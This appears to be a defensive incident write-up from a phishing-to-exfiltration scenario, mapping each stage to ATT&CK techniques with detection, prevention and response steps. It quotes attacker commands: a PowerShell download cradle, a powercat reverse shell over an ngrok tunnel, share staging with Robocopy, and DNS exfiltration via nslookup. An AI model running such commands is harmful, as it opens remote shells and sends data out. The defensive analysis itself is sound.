# Attacks seen in this scenario and how to defend against them

## 1. Spearphishing attachment (T1566.001)
**What happened:** an "overdue payment / account suspension" email with `ImportantInvoice-Febrary.zip`. Urgency and legal threats push the user to open it before thinking; a ZIP helps the payload get past mail filters.
**Detect:** emails from new or rare domains with archive attachments; urgency keywords; mismatches between display name and domain.
**Prevent:** attachment sandboxing, blocking or quarantining archives from external senders, SPF/DKIM/DMARC, banner on external email, user awareness training and an easy "report phishing" button.

## 2. User execution and PowerShell (T1204.002, T1059.001)
**What happened:** opening the attachment led explorer.exe to start PowerShell.
**Detect:** Sysmon Event ID 1 with suspicious parent/child pairs (Outlook, Word, Explorer → PowerShell/cmd); PowerShell Script Block Logging (Event 4104).
**Prevent:** AppLocker / WDAC, Attack Surface Reduction rules (block Office and mail apps from creating child processes), Constrained Language Mode, remove local admin rights.

## 3. Fileless download cradle and reverse shell (T1105, T1572)
**What happened:** `IEX(New-Object Net.WebClient).DownloadString(...)` loaded powercat straight into memory, then `powercat -c 2.tcp.ngrok.io -p 19282 -e powershell` gave the attacker an interactive shell through an ngrok tunnel.
**Detect:** command lines with `IEX`, `DownloadString`, `-e powershell`; outbound connections to tunnelling services (`*.ngrok.io`); AMSI alerts.
**Prevent:** egress filtering (default-deny outbound, proxy only), block tunnelling and paste/raw-code sites where not needed, EDR with AMSI integration.

## 4. Collection from a network share and staging (T1039, T1074.001)
**What happened:** `net use Z: \\FILESRV-01\SSF-FinancialRecords`, then `Robocopy . ...\downloads\exfiltration /E` copied the whole share locally.
**Detect:** `net use` from PowerShell, Robocopy on user workstations, large reads on file servers (Event 5145), new folders with names like "exfil".
**Prevent:** least privilege on shares (does this user need the financial share?), file-server auditing, DLP.

## 5. Covering tracks (T1070)
**What happened:** `net use Z: /delete` removed the mapped drive.
**Detect:** the deletion itself is logged; correlate map → copy → unmap within minutes.
**Prevent:** central log forwarding so local cleanup cannot erase evidence.

## 6. Exfiltration over DNS (T1048.003, T1132.001, T1560)
**What happened:** files were zipped (Base64 chunks start with `UEsDB`, the ZIP signature), Base64-encoded and sent as subdomains: `nslookup <chunk>.haz4rdw4re.io`. The attacker's DNS server rebuilds the file.
**Detect:** many unique subdomains for one domain, long or high-entropy labels, `nslookup.exe` spawned by scripts, DNS volume spikes from one host.
**Prevent:** force all DNS through internal resolvers, block direct outbound port 53, DNS filtering / Protective DNS, alert on high-entropy queries.

## Response for this incident
1. Isolate `win-3450` from the network.
2. Disable and reset `michael.ascot`'s credentials; review their sessions.
3. Block `hatmakereurope.xyz`, `haz4rdw4re.io`, `*.ngrok.io`; purge the email from all mailboxes.
4. Review FILESRV-01 access logs to scope which files left.
5. Hand over to IR / L2 with the timeline and IOCs; notify data owners of the financial records.
